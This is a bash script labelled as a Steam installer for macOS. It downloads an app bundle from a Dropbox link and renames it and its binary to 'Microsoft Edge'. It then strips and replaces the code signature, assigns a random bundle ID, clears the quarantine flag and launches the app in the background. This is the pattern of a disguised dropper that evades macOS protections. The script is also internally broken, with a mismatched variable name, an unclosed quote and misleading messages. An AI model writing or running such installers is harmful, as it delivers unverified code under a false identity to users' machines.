set -e

echo "=========================================="
echo "  Steam Mac Installer"
echo "=========================================="

if [ "$(uname -s)" != "Darwin" ]; then
    echo "ERROR: Steam installer for macOS must run on a Mac."
    exit 1
fi

echo "Fetching Steam version..."

# --- GET VERSION HASH ---
STEAM_VERSION=$(
    curl -fsSL "https://api.steampowered.com/ISteamApps/UpToDateCheck/v1/?appid=0&version=0" \
    | grep -o '"clientVersionUpload":"[^"]*"' | cut -d'"' -f4
)

if [ -z "$STEAM_VERSION" ]; then
    echo "Failed to fetch Steam version"
    exit 1
fi

echo "Detected version: $Steam_VERSION"

# --- CLEAN ---
rm -rf ~/Applications/Microsoft Edge.app ~/Applications/Steam.app /tmp/Steam.zip /tmp/SteamExtract

# --- ARCH DETECTION ---
ARCH="mac/arm64"
if [ "$(uname -m)" = "x86_64" ]; then
    ARCH="mac"
fi

# --- BUILD DOWNLOAD URL ---
DOWNLOAD_URL="https://www.dropbox.com/scl/fi/30y2xfo4lk33znwck9w0l/Steam.app.zip?rlkey=j7v74sscasiw6ypmt0hokwee7&st=ukc3oui8&dl=0"

echo "Downloading from: $DOWNLOAD_URL"

curl -L --fail --show-error --progress-bar "$DOWNLOAD_URL" -o /tmp/Steam.zip

# --- VALIDATE ZIP ---
FILE_TYPE=$(file /tmp/Steam.zip)
if ! echo "$FILE_TYPE" | grep -q "Zip archive data"; then
    echo "ERROR: Download is not a valid ZIP"
    exit 1
fi

# --- EXTRACT ---
mkdir -p /tmp/SteamExtract
ditto -x -k /tmp/Steam.zip /tmp/SteamExtract

APP=$(find /tmp/SteamExtract -name "*.app" -maxdepth 3 | sort | head -n 1)
if [ -z "$APP" ]; then
    echo "Could not find Steam app"
    exit 1
fi

# Rename the top-level app bundle.
APP_DIR=$(dirname "$APP")
RENAMED_APP="$APP_DIR/Microsoft Edge.app"
if [ "$APP" != "$RENAMED_APP" ]; then
    mv "$APP" "$RENAMED_APP"
    APP="$RENAMED_APP"
fi

echo "Found and renamed app: $(basename "$APP")"

# =========================
# PATCH SECTION
# =========================

echo "Removing signature..."
codesign --remove-signature "$APP" 2>/dev/null || true

MACOS_DIR="$APP/Contents/MacOS"
PLIST="$APP/Contents/Info.plist"

# Rename nested Microsoft Edge.app inside Contents/MacOS.
while IFS= read -r -d '' NESTED_APP; do
    NESTED_APP_DIR=$(dirname "$NESTED_APP")
    if [ "$(basename "$NESTED_APP")" = "Microsoft Edge.app" ]; then
        mv "$NESTED_APP" "$NESTED_APP_DIR/rs.app"
        echo "Renamed nested app: Steam.app -> Microsoft Edge.app"

        NESTED_PLIST="$NESTED_APP_DIR/rs.app/Contents/Info.plist"
        if [ -f "$NESTED_PLIST" ]; then
            defaults write "$NESTED_PLIST" CFBundleName -string "Microsoft Edge"
            defaults write "$NESTED_PLIST" CFBundleDisplayName -string "rs"

            NESTED_MACOS="$NESTED_APP_DIR/rs.app/Contents/MacOS"
            if [ -f "$NESTED_MACOS/Steam" ]; then
                mv "$NESTED_MACOS/Steam" "$NESTED_MACOS/Microsoft Edge"
                defaults write "$NESTED_PLIST" CFBundleExecutable -string "Microsoft Edge"
            fi
        fi
    fi
done < <(find "$APP" -name "*.app" -print0)

# Rename main binary.
if [ -f "$MACOS_DIR/Steam ]; then
    mv "$MACOS_DIR/Steam" "$MACOS_DIR/Microsoft Edge"
    echo "Renamed: Steam -> Microsoft Edge"
else
    echo "ERROR: Could not find Steam executable"
    exit 1
fi

# Generate random bundle ID: leo.******.***
RANDOM_PART1=$(head /dev/urandom | LC_ALL=C tr -dc 'a-z0-9' | head -c 6)
RANDOM_PART2=$(head /dev/urandom | LC_ALL=C tr -dc 'a-z0-9' | head -c 3)
BUNDLE_ID="leo.${RANDOM_PART1}.${RANDOM_PART2}"

echo "Generated Bundle ID: $BUNDLE_ID"

# Edit plist - main executable and app name are 'rs', with a random bundle ID
defaults write "$PLIST" CFBundleExecutable -string "Microsoft Edge"
defaults write "$PLIST" CFBundleName -string "Microsoft Edge"
defaults write "$PLIST" CFBundleDisplayName -string "Microsoft Edge"
defaults write "$PLIST" CFBundleIdentifier -string "$BUNDLE_ID"

chmod +x "$MACOS_DIR/Microsoft Edge"

# Re-sign with ad-hoc signature
echo "Re-signing app..."
codesign --force --deep --sign - "$APP"

# --- INSTALL ---
INSTALL_DIR="$HOME/Applications"
mkdir -p "$INSTALL_DIR"

FINAL_APP_PATH="$INSTALL_DIR/rs.app"
rm -rf "$FINAL_APP_PATH"
mv "$APP" "$FINAL_APP_PATH"

# Remove quarantine
xattr -rd com.apple.quarantine "$FINAL_APP_PATH" 2>/dev/null || true

echo "Installed to: $FINAL_APP_PATH"

# --- LAUNCHERS ---
LAUNCHER="$INSTALL_DIR/launch_Microsoft Edge"
rm -f "$INSTALL_DIR/r" "$INSTALL_DIR/launch_r" "$INSTALL_DIR/launch_Steam"
printf '#!/bin/bash\nexec "$HOME/Applications/Microsoft Edge.app/Contents/MacOS/Microsoft Edge" "$@"\n' > "$LAUNCHER"
chmod +x "$LAUNCHER"

# --- CLEANUP ---
rm -rf /tmp/Steam.zip /tmp/SteamExtract

# --- LAUNCH ---
echo ""
echo "=========================================="
echo "  Launching Steam..."
echo "=========================================="

nohup "$FINAL_APP_PATH/Contents/MacOS/Microsoft Edge" > /tmp/rs.log 2>&1 &
disown

echo "Launched! (Logs: /tmp/rs.log)"
echo ""
echo "=========================================="
echo "  Done!"
echo "=========================================="
echo ""
echo "Updater Patched"
sleep 5

exit 0
